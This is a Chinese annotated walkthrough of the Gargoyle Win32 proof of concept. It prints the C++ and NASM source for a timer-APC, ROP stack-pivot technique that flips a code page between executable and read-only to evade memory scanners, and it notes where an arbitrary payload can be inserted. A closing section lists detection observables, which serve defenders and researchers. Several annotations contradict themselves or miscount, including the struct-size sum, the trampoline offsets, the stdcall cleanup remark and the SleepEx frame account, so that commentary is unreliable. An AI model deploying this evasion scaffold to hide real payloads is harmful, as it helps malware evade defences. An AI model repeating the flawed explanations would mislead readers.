# Gargoyle Win32 源码逐段注释：定时器 APC、栈切换与 `SleepEx` 重入

本文对照库内原文 `上游原文/Gargoyle/`（上游 `jlospinoso/gargoyle` 提交 `a773c2ff20758b7fa480a3708e154a3999c40e13`，AGPL-3.0），拆 `main.cpp`（393 行）、`setup.nasm`（113 行）与 `gadget.nasm`（5 行）的关键片段并补写中文注释。代码块是原文，行号指各自文件行号。机制背景见 [机制与源码拆解.md](../机制与源码拆解.md) 第 6 节；x64 版本另见 [Gargoyle-x64重入PIC逐段注释.md](Gargoyle-x64重入PIC逐段注释.md)。

整体模型：主程序把 `setup.pic` 载入一个可执行页、把它的页权限先设为 `PAGE_EXECUTE_READ`，调用一次 `setup.pic` 入口；入口建立一个周期 15 秒、完成例程为“系统 DLL 里的 `pop ecx; pop esp; ret` gadget”的可等待定时器，然后进入 `SleepEx(INFINITE, TRUE)` 前把 `setup.pic` 页改成 `PAGE_READONLY`。之后每 15 秒 APC 派发：gadget 把栈切到 `StackTrampoline`，`ret` 跳到 `VirtualProtectEx` 把 `setup.pic` 改回可执行，`VirtualProtectEx` 的返回地址是 `setup.pic` 入口，于是代码重入、再设回只读、再睡——循环往返。

## 1. `main.cpp` 第 19–33 行：常量与 gadget 候选

原文：`上游原文/Gargoyle/main.cpp:19-33`。

```cpp
namespace {
  typedef void(*callable)(void*);
  typedef tuple<void*, size_t> MyTuple;
  typedef BOOL(WINAPI* IsWow64Process2Fn)(HANDLE, USHORT*, USHORT*);
  constexpr DWORD invocation_interval_ms = 15 * 1000;
  constexpr size_t stack_size = 0x10000;

#ifndef IMAGE_FILE_MACHINE_ARM64EC
  constexpr USHORT IMAGE_FILE_MACHINE_ARM64EC = 0xA641;
#endif

  constexpr array<array<uint8_t, 3>, 2> rop_gadget_candidates{ {
    { 0x59, 0x5C, 0xC3 },                   // pop ecx; pop esp; ret
    { 0x58, 0x5C, 0xC3 }                    // pop eax; pop esp; ret
  } };
```

注释：

- `callable = void(*)(void*)`：`setup.pic` 入口按 `__cdecl` 只取一个 `void*` 参数，第 377 行 `reinterpret_cast<callable>(setup_memory)(&config)` 以 `Workspace.config` 地址调用。
- `invocation_interval_ms = 15000`：这两个字节同时进入 `config.interval`（第 351 行）与 `SetWaitableTimer` 的 `lPeriod`（`setup.nasm:46-47`）。周期 15 秒的定时器在系统里是显眼的，属于可观测特征。
- `stack_size = 0x10000`：`Workspace` 内 `uint8_t stack[stack_size]`，与 `setup.nasm:24` 的 `lea esp, [ebx + Configuration.trampoline - 4]` 配套——栈顶设置在 `trampoline` 数组之前 4 字节，往低地址方向生长，空间即 64 KB 的 `stack`。
- `rop_gadget_candidates` 两个 3 字节序列，分别 `pop ecx; pop esp; ret` 与 `pop eax; pop esp; ret`。x86 上作为 APC 完成例程被调用时，栈布局是“返回地址 / 参数1 / 参数2 / 参数3”（stdcall，实际 TimerAPCProc 是 `__stdcall` 三参数），两条 `pop` 吃掉返回地址与 1 个参数（或再加 1 个参数），随后 `pop esp` 把 `esp` 设为下一个栈槽里的值——`SetWaitableTimer` 的 `lpArg` 被传为 `trampoline_addr`（`setup.nasm:42-43`），所以正好落在 `StackTrampoline` 的首槽 `VirtualProtectEx` 上（见 3 节）。第二个候选的 `pop eax` 只是“弹出掉一个寄存器不做更改”的替代。

## 2. `main.cpp` 第 35–70 行：与汇编对齐的结构体

原文：`上游原文/Gargoyle/main.cpp:35-70`。

```cpp
  /// Mirrors the NASM Configuration layout consumed by setup.nasm.
  struct SetupConfiguration {
    uint32_t initialized;
    void* setup_address;
    uint32_t setup_length;
    void* VirtualProtectEx;
    void* SleepEx;
    void* CreateWaitableTimer;
    void* SetWaitableTimer;
    void* MessageBox;
    void* tramp_addr;
    void* sleep_handle;
    uint32_t interval;
    void* target;
    uint8_t shadow[8];
  };

  /// Holds the VirtualProtectEx call frame used when the ROP gadget pivots back.
  struct StackTrampoline {
    void* VirtualProtectEx;
    void* return_address;
    void* current_process;
    void* address;
    uint32_t size;
    uint32_t protections;
    void* old_protections_ptr;
    uint32_t old_protections;
    void* setup_config;
  };

  /// Owns all mutable memory needed by the PIC: configuration, scratch stack, and trampoline.
  struct Workspace {
    SetupConfiguration config;
    uint8_t stack[stack_size];
    StackTrampoline tramp;
  };
```

注释：

- 32 位下字段逐个 4 字节：`SetupConfiguration` 共 1*4 + 10*4 + 1*4 + 1*4 + 8 = 56 字节（`initialized`、`setup_address`、`setup_length`、7 个函数/句柄指针 `VirtualProtectEx`…`tramp_addr`、`sleep_handle`、`interval`、`target`、`shadow[8]`）；与 `setup.nasm:3-19` 的 `STRUC Configuration` 字段顺序一一对应，靠“两边顺序同一”保证，没有 `static_assert`（x64 版才加了 `static_assert`）。改一边不改另一边就是栈/配置错位，直接崩。
- `StackTrampoline` 是一帧“`VirtualProtectEx(GetCurrentProcess(), address, size, PAGE_EXECUTE_READ, &old_protections)` 的调用帧”：`VirtualProtectEx` 是 gadget `ret` 落到的地址（`pop esp` 后 `ret` 弹出首槽），`return_address` 是 `VirtualProtectEx` 的返回地址（`launch` 第 332 行设为 `setup_memory`），其后 `current_process/address/size/protections/old_protections_ptr` 是 5 个参数，`old_protections/setup_config` 是给后续用的本地数据。`pop esp` 后栈顶指向 `StackTrampoline` 首槽，`ret` 弹 `VirtualProtectEx` 指针，`esp` 指向 `return_address`——因此 `VirtualProtectEx` 入口的 `esp+4` 起正是 `current_process` 起 5 个参数，符合 stdcall 传参约定。`protections` 第 327 行设为 `PAGE_EXECUTE_READ`。
- `Workspace` 在进程里由 `VirtualAllocEx(..., PAGE_READWRITE)` 分配（第 208–213 行），不被 `setup.pic` 的页保护切换影响，所以 `StackTrampoline` 和 64 KB 栈在 `setup.pic` 休眠期间仍可读写。

## 3. `main.cpp` 第 305–378 行：`launch` 装配 trampoline、配置与入口调用

原文：`上游原文/Gargoyle/main.cpp:305-378`。

```cpp
/// Wires together the PIC, gadget, trampoline, scratch stack, and demo payload.
void launch(const string& setup_pic_path, const string& gadget_system_dll_filename, const string& gadget_pic_path) {
  printf("[ ] Allocating executable memory for \"%s\".\n", setup_pic_path.c_str());
  void* setup_memory; size_t setup_size;
  tie(setup_memory, setup_size) = allocate_pic(setup_pic_path);
  printf("[+] Allocated %zu bytes for PIC.\n", setup_size);

  auto use_system_dll{ true };
  printf("[ ] Configuring ROP gadget.\n");
  auto gadget = get_gadget(use_system_dll, gadget_system_dll_filename, gadget_pic_path);
  auto gadget_memory = gadget.address;
  ...
  auto& scratch_memory = allocate_workspace();
  auto& config = scratch_memory.config;
  auto& tramp = scratch_memory.tramp;
  ...
  tramp.old_protections_ptr = &tramp.old_protections;
  tramp.protections = PAGE_EXECUTE_READ;
  tramp.current_process = GetCurrentProcess();
  tramp.VirtualProtectEx = VirtualProtectEx;
  tramp.size = static_cast<uint32_t>(setup_size);
  tramp.address = setup_memory;
  tramp.return_address = setup_memory;
  tramp.setup_config = &config;
  ...
  config.setup_address = setup_memory;
  config.setup_length = static_cast<uint32_t>(setup_size);
  config.VirtualProtectEx = VirtualProtectEx;
  config.SleepEx = SleepEx;
  config.CreateWaitableTimer = CreateWaitableTimerW;
  config.SetWaitableTimer = SetWaitableTimer;
  config.MessageBox = MessageBoxA;
  config.tramp_addr = &tramp;
  config.interval = invocation_interval_ms;
  config.target = gadget_memory;
  ...
  reinterpret_cast<callable>(setup_memory)(&config);
}
```

（节选；未改动处略。）

注释：

- `allocate_pic`（第 216–234 行）先 `VirtualAllocEx(..., PAGE_EXECUTE_READWRITE)`、读入 `.pic` 字节，再 `VirtualProtectEx(..., PAGE_EXECUTE_READ, &old_protection)` 降为 RX。`setup.pic` 的初始保护是 RX，`gadget.pic`（若使用）同样 RX。这里是 `PAGE_EXECUTE_READ` 而不是 RWX——与 Cronos/Ekko 在休眠前才开始改权限的模型不同：Gargoyle 的目标页从一开始就不允许写入，`PAGE_READONLY` 只在休眠期间出现。
- `get_gadget`（第 285–303 行）先查系统 DLL（第 237–282 行 `get_system_dll_gadget`：`LoadLibraryA` 后用 `ImageNtHeader` 遍历 `IMAGE_SCN_MEM_EXECUTE` 节，`std::search` 找 `59 5C C3` 或 `58 5C C3`），找不到才 `allocate_pic("gadget.pic")` 分配回退 `gadget.nasm`（`pop eax; pop esp; ret`）的 3 字节页。系统 DLL 命中时 gadget 地址位于 DLL 的 `.text` 一类可执行节——检测上“`VirtualProtectEx` 的返回地址落在 `mshtml.dll` 的可执行节”是反常点（见《机制与源码拆解》第 9 节）。
- `tramp.old_protections_ptr = &tramp.old_protections` 指向 `StackTrampoline` 内自己的 `old_protections`；`VirtualProtectEx` 的第 5 个参数是 `LPDWORD lpflOldProtect`，写回这里（4 字节），不会写坏别的字段。注意：每次重入都会写同一个 `old_protections`。
- `tramp.return_address = setup_memory` 和 `config.tramp_addr = &tramp` 是全局的核心：APC 让 `esp` 跳到 `&tramp`，`ret` 到 `VirtualProtectEx(tramp.VirtualProtectEx)`，`VirtualProtectEx` 的 `ret` 再跳到 `return_address = setup_memory`，于是 `setup.pic` 入口再次运行——和一个普通函数调用的区别只是“谁写栈”。
- 第 377 行：`reinterpret_cast<callable>(setup_memory)(&config)`，即 `setup.pic` 入口调用一次，`void*` 参数就是 `config`。

## 4. `setup.nasm` 第 3–19 行：NASM 端配置结构

原文：`上游原文/Gargoyle/setup.nasm:3-19`。

```nasm
STRUC Configuration
.initialized: RESD 1
.setup_addr: RESD 1
.setup_length: RESD 1
.VirtualProtectEx: RESD 1
.SleepEx: RESD 1
.CreateWaitableTimer: RESD 1
.SetWaitableTimer: RESD 1
.MessageBox: RESD 1
.trampoline_addr: RESD 1
.sleep_handle: RESD 1
.interval: RESD 1
.gadget: RESD 1
.shadow: RESD 2
.stack: RESB 0x10000
.trampoline: RESD 9
ENDSTRUC
```

注释：

- `shadow: RESD 2`（8 字节）在汇编侧名字是 `shadow`、在 C 侧是 `SetupConfiguration.shadow[8]`。它在 `SetWaitableTimer` 的 `lpDueTime` 位置（`setup.nasm:48-49` 把 `lea ecx, [ebx + Configuration.shadow]` 作为 `lpDueTime` 压栈）：x86 `LARGE_INTEGER` 8 字节，`shadow` 全零 ⇒ `lpDueTime = 0` 相对时间 0（立即到期），`lPeriod = interval`（15 s）⇒ 首次立即触发、此后 15 s 周期。**这个 `shadow` 与 x64 调用约定的 shadow space 无关**，名字相同纯属巧合（读代码时可别混）。
- `.stack: RESB 0x10000` 与 `.trampoline: RESD 9`（36 字节）在 `Configuration` 之后紧接着放——`Workspace` 里 C 侧没有对应的 `stack` 与 `trampoline` 命名成员，但 C 侧 `Workspace` 布局是 `config` 后 `stack[0x10000]` 后 `tramp`，正好与汇编侧的 `Configuration` 末尾的 `.stack`+`.trampoline` 对齐：`lea esp, [ebx + Configuration.trampoline - 4]` 的 `trampoline` 是 `Configuration` 结构内偏移，指向 `Workspace.tramp` 的起始附近（差 `RESD 9`=36 字节与 `StackTrampoline` 40 字节的错位由“`trampoline-4` 当作栈顶、`esp` 装满往低地址长 64 KB 落在 `stack` 区”承担；`esp` 在 `tramp` 起点前 40 字节附近与 C 侧 `stack` 末尾对齐即可）。C 侧 `Workspace` 的 `tramp` 起点与汇编 `Configuration.trampoline` 的偏移是同一地址（因为 C 侧 `stack` 的 0x10000 字节含在 C `Workspace` 的 `stack` 成员；两者的偏移差只有“C 侧 `config` 56 字节 vs 汇编侧 `Configuration` 到 `.stack` 前 56 字节”这一点，后面 `stack` 与 `trampoline` 长度一致——**这依赖编译器不给 `Workspace` 加填充与 C 结构无 packing 偏差，属隐含约定**）。
- `.shadow` 在 C 侧是 `uint8_t shadow[8]`、汇编侧是 `RESD 2`，都是 8 字节。

## 5. `setup.nasm` 第 21–61 行：栈切换、建定时器、登记录入点

原文：`上游原文/Gargoyle/setup.nasm:21-61`。

```nasm
; Call me like void (*__cdecl callable)(void* workspace);

	mov ebx, [esp+4] ; Configuration in ebx now
	lea esp, [ebx + Configuration.trampoline - 4] ; Bottom of "stack"
	mov ebp, esp

	; If we're initialized, skip to trampoline fixup
	mov edx, [ebx + Configuration.initialized]
	cmp edx, 0
	jne reset_trampoline

	; Create the timer
	push 0
	push 0
	push 0
	mov ecx, [ebx + Configuration.CreateWaitableTimer]
	call ecx
	mov [ebx + Configuration.sleep_handle], eax

	; Set the timer
	push 0
	mov ecx, [ebx + Configuration.trampoline_addr]
	push ecx
	mov ecx, [ebx + Configuration.gadget]
	push ecx
	mov ecx, [ebx + Configuration.interval]
	push ecx
	lea ecx, [ebx + Configuration.shadow]
	push ecx
	mov ecx, [ebx + Configuration.sleep_handle]
	push ecx
	mov ecx, [ebx + Configuration.SetWaitableTimer]
	call ecx

	; Set the initialized bit
	mov [ebx + Configuration.initialized], dword 1
	
	; Replace the return address on our trampoline
reset_trampoline:
	mov ecx, [ebx + Configuration.VirtualProtectEx]
	mov [ebx + Configuration.trampoline], ecx
```

注释：

- 第 23–25 行：入口一进来把 `esp` 切到 `Configuration.trampoline - 4`，`ebp` 记下这个“栈基”；此后的栈都是 `Workspace.stack` 的 64 KB，不再用调用者栈。`ebp` 在业务代码之后（第 78 行 `mov esp, ebp`）恢复——但此时 `ebp` 已是切过的栈，回不去调用者栈；`setup.pic` 根本不 `ret` 到 C 调用者，它是一个循环。
- 第 28–30 行：`initialized` 非 0 就跳 `reset_trampoline`。首次调用（C 侧 `Workspace` 被 `RtlSecureZeroMemory` 清零）走创建分支；之后每次从 APC 经 trampoline 重入，都会看到 `initialized=1`，跳过 `CreateWaitableTimerW`/`SetWaitableTimer`，直接重写 trampoline 首槽。这就是循环维持的关键：**定时器只建一次，trampoline 首槽在每次重入前被恢复成 `VirtualProtectEx`**（因为上一次它被 `ret` 弹走了……不，`ret` 读并不修改槽内的值；重写只是保险，防止某处覆写，见注释第 58 行“Replace the return address on our trampoline”）。
- 第 32–38 行：`CreateWaitableTimerW(NULL, FALSE, NULL)` 三参数全 0：不命名、自动重置（`bManualReset=FALSE`）、默认安全属性。返回的句柄存 `sleep_handle`。注意 `CreateWaitableTimerW` 与 `createwaitabletimerw` 的 stdcall 约定：调用方清栈，代码用 `push` 压参数后 `call`，没有 `add esp, 0xc`——32 位 stdcall 由被调方清栈，正确。
- 第 40–53 行：`SetWaitableTimer(hTimer, &dueTime, lPeriod, pfnCompletionRoutine, lpArg, fResume)` 的参数由右到左压栈：
  1. `push 0` → `fResume = FALSE`；
  2. `push trampoline_addr` → `lpArg`（即 `lpArg` 接收者就是把 `pfnCompletionRoutine` 当 `TimerAPCProc(lpArg, low, high)` 的第一个参数传进去的值）——在 `TimerAPCProc` 里 `lpArg` 就是 `trampoline_addr`，且因为 `SetWaitableTimer` 不直接把 `lpArg` 当回调，被调方清栈规则仍成立；
  3. `push gadget` → `pfnCompletionRoutine`；
  4. `push interval` → `lPeriod`；
  5. `push &shadow` → `lpDueTime`（8 字节全 0）；
  6. `push sleep_handle` → `hTimer`。
  每个 `push ecx` 之前先 `mov ecx, [ebx+...]`。顺序正确：栈顶就是第一个参数。
- 第 56 行：`initialized = 1`。**没有检查 `SetWaitableTimer` 是否成功**——两者都失败时 `initialized` 仍被置 1，后面的循环就只是不会再建定时器、也永不被 APC 叫醒（线程停在 `SleepEx(INFINITE, TRUE)` 里）。
- 第 59–61 行：`mov ecx, [ebx+VirtualProtectEx]` 写进 `Configuration.trampoline` 首槽（对照 C 侧 `Workspace.stack` 之后紧邻的 `Workspace.tramp` 首字段 `tramp.VirtualProtectEx`——`tramp` 是在 C 侧 `Workspace` 里，而汇编里 `Configuration.trampoline` 是该 `Workspace.tramp` 的别名）。第 334 行 C 侧打印“Stack pivot target: APC gadget pivots to trampoline”，两者同一个地址。

## 6. `setup.nasm` 第 63–81 行：业务代码与恢复栈

原文：`上游原文/Gargoyle/setup.nasm:63-81`。

```nasm
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
	;;;; Arbitrary code goes here. Note that the
	;;;; default stack is pretty small (65k).
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
	; Pop a MessageBox as example
	push 0          ; null
	push 0x656c796f ; oyle
	push 0x67726167 ; garg
	mov ecx, esp
	push 0x40       ; Info box
	push ecx        ; ptr to 'gargoyle' on stack
	push ecx        ; ptr to 'gargoyle' on stack
	push 0
	mov ecx, [ebx + Configuration.MessageBox]
	call ecx
	mov esp, ebp
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
```

注释：

- 第 69–70 行用两个 4 字节立即数拼出 `"gargoyle"`（小端：`0x67726167` = `garg`、`0x656c796f` = `oyle`）放在栈上，`esp` 就是字符串地址；`push 0` 先放 NUL。`MessageBoxA(hwnd=NULL, lpText=esp, lpCaption=esp, uType=0x40)`：`push 0x40` → `uType = MB_ICONINFORMATION(0x40)`，`push ecx` ×2 → `lpCaption` 与 `lpText` 都指向同一字符串。
- 第 78 行 `mov esp, ebp`：业务代码在栈上局部开了空间（MessageBoxA 的 4 个参数 + 字符串）后，把 `esp` 恢复到进入业务代码时的位置（`ebp` 是栈顶初始值）。这保证后面压 `SleepEx`/`VirtualProtectEx` 参数时的栈布局可预测——这是“下一次重入时从同一个位置再走一遍”的前提。
- 任何人都可以在这里（第 63–81 行之间）插入“真正的载荷”，`setup.pic` 的循环会在每次被 APC 重入时再执行一次这一段；这就是 Gargoyle 的“业务代码在这里”的含义。

## 7. `setup.nasm` 第 83–113 行：`SleepEx` 两层帧与尾跳 `VirtualProtectEx`

原文：`上游原文/Gargoyle/setup.nasm:83-113`。

```nasm
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
	;;;; Time to setup tail calls to go down
	;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
	; Setup arguments for SleepEx x1
	push 1
	push 0xFFFFFFFF
	push 0 ; Return address never ret'd

	; Setup arguments for SleepEx x2
	push 1
	push 0xFFFFFFFF
	; Tail call to SleepEx
	mov ecx, [ebx + Configuration.SleepEx]
	push ecx
	
	; Setup arguments for VirtualProtectEx
	lea ecx, [ebx + Configuration.shadow]
	push ecx
	push 2 ; PAGE_READONLY
	mov ecx, [ebx + Configuration.setup_length]
	push ecx
	mov ecx, [ebx + Configuration.setup_addr]
	push ecx
	push dword 0xffffffff
	; Tail call to SleepEx
	mov ecx, [ebx + Configuration.SleepEx]
	push ecx

	; Jump to VirtualProtectEx
	mov ecx, [ebx + Configuration.VirtualProtectEx]
	jmp ecx
```

注释：

- 第 86–96 行构造 `SleepEx` 的两层帧。`SleepEx(dwMilliseconds = 0xFFFFFFFF, bAlertable = TRUE)`（stdcall，两个参数）：
  - 第二层（最内层）从 `[esp]` 起是 `SleepEx`、`0xFFFFFFFF`、`1`，`ret` 后回到第一层的 `SleepEx`；
  - 第一层从上一层位置起是 `SleepEx`、`0xFFFFFFFF`、`1`、`0`（四个 dword：`SleepEx` 地址、参数 1、参数 2、返回地址占位 `0`）。
  - 当第一次 `SleepEx` 因 APC 返回（`WAIT_IO_COMPLETION`），它的 `ret` 弹到的地址是第二层 `SleepEx` 的地址——又进了一次 `SleepEx`。第二层 `SleepEx` 的返回地址是 `0`（“Return address never ret'd”）；它被 APC 打断也只会 `ret` 到 0。这就是“双层停驻”：第一层是 APC 重入的落点，第二层让线程停在另一个可警告等待上，使 APC 可以被反复派发。
  - 实际上第 94–96 行的 `push ecx`（`SleepEx` 指针）是第二层帧最顶；第 86–89 行是第一层帧的 `SleepEx` 指针位置吗？——从地址增长方向看，第 87–89 行先压的 `1, 0xFFFFFFFF, 0` 位于高地址，第 92–96 行压的 `1, 0xFFFFFFFF, SleepEx 指针` 位于低地址。`VirtualProtectEx` 的返回地址是第 108–109 行的 `SleepEx` 指针（返回时进入 `SleepEx`），其参数（第 99–106 行）位于更低地址——这是一次 stdcall 调用：`VirtualProtectEx(hProcess, lpAddress, dwSize, flNewProtect, lpflOldProtect)` 的参数是 `0xFFFFFFFF`、`setup_addr`、`setup_length`、`2`、`&shadow`。**`&shadow` 作为 `lpflOldProtect`**（写 4 字节进 `shadow`，不影响 `lpDueTime` 的 8 字节里被写完后的值——`shadow` 是 8 字节、`LPDWORD` 只写 4 字节）。调用 `VirtualProtectEx` 时返回地址就是第 108–109 行压的 `SleepEx` 指针，所以 `VirtualProtectEx` 返回后直接进入 `SleepEx(0xFFFFFFFF, TRUE)` 的第一层，地址停在 `[esp]` 指向的第 89 行 `0`。
  - 归纳执行顺序：`setup.pic` 重入 → 业务代码 → `jmp VirtualProtectEx(…, PAGE_READONLY, &shadow)` → `VirtualProtectEx` 返回跳到 `SleepEx`（第一层）→ 第一层 `SleepEx` 返回地址是 `SleepEx`（第二层）→ 第二层返回地址 `0`（永不返回）。线程在两层 `SleepEx` 之间循环，每一层都是可警告等待，APC 随时可以进入。
- 第 99–106 行：`PAGE_READONLY = 2`（`0x02`），`setup_addr`/`setup_length` 来自 `config`。`0xFFFFFFFF` 是 `GetCurrentProcess()` 伪句柄（-1）。
- 第 108–109 行：`push SleepEx 指针`，作为刚才那次 `VirtualProtectEx` 的“返回地址”——注意不是 `call` 而是 `jmp ecx`（第 113 行）所以 `esp` 指向的就是这枚返回地址。`jmp ecx` 到 `VirtualProtectEx` 后，`esp` 布局：`[esp]`= SleepEx 指针（返回地址）、其后 5 个参数。

## 8. `gadget.nasm` 第 1–5 行：3 字节 gadget 与 `StackTrampoline` 的对接

原文：`上游原文/Gargoyle/gadget.nasm:1-5`。

```nasm
BITS 32

	pop eax
	pop esp
	ret
```

注释：

- 这个 3 字节 `pop eax; pop esp; ret` 与 `main.cpp:30-33` 的第二个候选一致，对应 `get_gadget` 的回退路径（`gadget.pic`，由 `allocate_pic` 分配为 RX）。第一个候选 `pop ecx; pop esp; ret` 只在系统 DLL 中存在（`get_system_dll_gadget` 在 `mshtml.dll` 等 DLL 里搜）。
- 当 APC 以 `TimerAPCProc(lpArg, low, high)`（stdcall，被调方清栈）调用时，栈上 `[esp]`=返回地址（ntdll 的 APC 派发器）、`[esp+4]`=`lpArg`（`trampoline_addr`）、`[esp+8]`=`low`、`[esp+12]`=`high`。但 `gadget` 被 `SetWaitableTimer`（第 44–45 行）作为 `pfnCompletionRoutine` 注册，它被调用的约定是 **stdcall 三参数**，所以 `[esp+4]` 是 `lpArg`：
  - `pop eax` 吃掉返回地址；
  - `pop esp` 把 `esp` 设为 `lpArg` 的**地址**还是**值**？`pop esp` 从当前栈顶弹出 4 字节到 `esp`——此时栈顶是 `lpArg` 槽（`[esp]` 经过第一次 pop 后即 `lpArg`），弹出来的是 `lpArg` 的值 = `&tramp`。**`esp = &tramp`**；
  - `ret` 弹出 `[&tramp]`，即 `StackTrampoline.VirtualProtectEx`，跳到 `VirtualProtectEx`；此时 `esp` 指向 `StackTrampoline.return_address`。
- 这正是 `StackTrampoline` 各字段的布局意图（第 52–63 行）：`return_address = setup_memory`（`launch` 第 332 行）是 `VirtualProtectEx` 的返回地址；其后 `current_process` 等是 5 个参数。`ret` 到 `VirtualProtectEx` 后，返回时跳到 `setup_memory`（`setup.pic` 入口），入口看到 `initialized=1`，重写 trampoline 首槽，重走业务代码，再把页改只读、进 `SleepEx` 两层。**循环闭合**。
- 注意 `gadget` 是 stdcall 三参数回调，但 gadget 自己执行 `ret`（相当于 `ret 0`）而不是 `ret 12`；被调方清栈这一步被 `pop esp` 的栈切换取代了，不需要清任何东西（原栈已经不在用了）。APC 派发器看到 `esp` 被换走不会报错，因为它用的是自己之前保存的栈帧。

## 9. 失败条件与可观察点（逐段对照）

- 第 23–25 行 `mov ebx, [esp+4]`：若 `setup.pic` 被非 `__cdecl` 方式调用（例如 `stdcall` 或从汇编直接 `call` 时没把 `config` 放栈顶），`ebx` 取到垃圾，后面所有 `[ebx+...]` 读写都错位；这是原地崩溃的最大来源。x64 版改由 `rcx` 传参（见 x64 注释）。
- 第 36–37 行 `call ecx`（`CreateWaitableTimerW`）返回值为 0 时不报错，`sleep_handle=0`，`SetWaitableTimer(0, ...)` 失败，`initialized` 仍会置 1（第 56 行）——**静默失败**，线程停在 `SleepEx` 里直到进程结束，看起来“没反应”。
- 第 44–45 行把系统 DLL 中任意一个恰好含 `59 5C C3` 或 `58 5C C3` 的位置当回调函数地址：`mshtml.dll` 版本更新后位置会变，或找到的字节只是数据区附近的偶然序列（不过只搜可执行节），找不到则用 `gadget.pic`（3 字节 `pop eax; pop esp; ret`，可执行、可读、非模块）。系统 DLL 命中时“回调函数地址在 mshtml.dll 内、却被当作 APC 完成例程调用”是直接可见的异常。
- 第 86–89 行 `push 0` 作为第二层 `SleepEx` 返回地址：**只要有任何代码让第二层 `SleepEx` 返回**（例如 `SleepEx` 的返回值被调用方继续使用，或在它上面 `ret`），就会跳到 0 崩溃。这是按设计“永不返回”的占位；调试器手动改 `eip` 或异常处理插一脚都可能触发。
- 第 99–106 行 `VirtualProtectEx` 的 `lpflOldProtect = &shadow`：`shadow` 是 8 字节零，写回旧保护值（`PAGE_EXECUTE_READ`=0x20）到首 4 字节；下一次 `SetWaitableTimer` 若再执行会把 `shadow` 当 8 字节 `dueTime` 解释（`0x20` = 相对 32 个 100ns 单位，立即到期）——因为 `initialized=1` 后不会再调用 `SetWaitableTimer`，这不成问题，但若把 `initialized` 归零手动重跑，首轮 `dueTime` 就变了。
- 第 108–113 行：`jmp ecx` 为尾跳，`VirtualProtectEx` 返回后进入 `SleepEx`；`SleepEx` 返回后又进入第二层 `SleepEx`。若 `VirtualProtectEx` 调用失败（返回 0），仍会照常跳到 `SleepEx`——保护没改成功，但代码继续跑，看起来一切正常；页上的可执行权限没被降下来，这是静默失效的一种情况。
- 可观察点（与检测映射对应）：进程里出现一个 15 秒周期的可等待定时器（匿名，`CreateWaitableTimerW` 无名字）；`setup.pic` 所在 `MEM_PRIVATE` 可执行页在 `PAGE_EXECUTE_READ` 与 `PAGE_READONLY` 之间周期性翻转；`VirtualProtectEx` 的调用来自 `mshtml.dll` 内的 `pop ecx; pop esp; ret` 地址，调用线程栈在 `SleepEx` → APC 派发器之间，`lpArg`/`lpDueTime` 指向一个 RW 的私有区（`Workspace`）；`VirtualProtectEx` 返回后跳入私有页 `setup_memory`——这些组合是 Gargoyle 的特征。
- 未在此逐段展开的 `main.cpp` 片段：第 77–205 行是结构体偏移的 `static_assert`、架构检测（`IsWow64Process2`）与打印函数、参数判定、错误字符串、保护名；第 208–282 行是 `allocate_workspace` / `allocate_pic` / `get_system_dll_gadget`；这些只影响“在哪找到 gadget”“如何分配”，不改变第 3–8 节的机制。
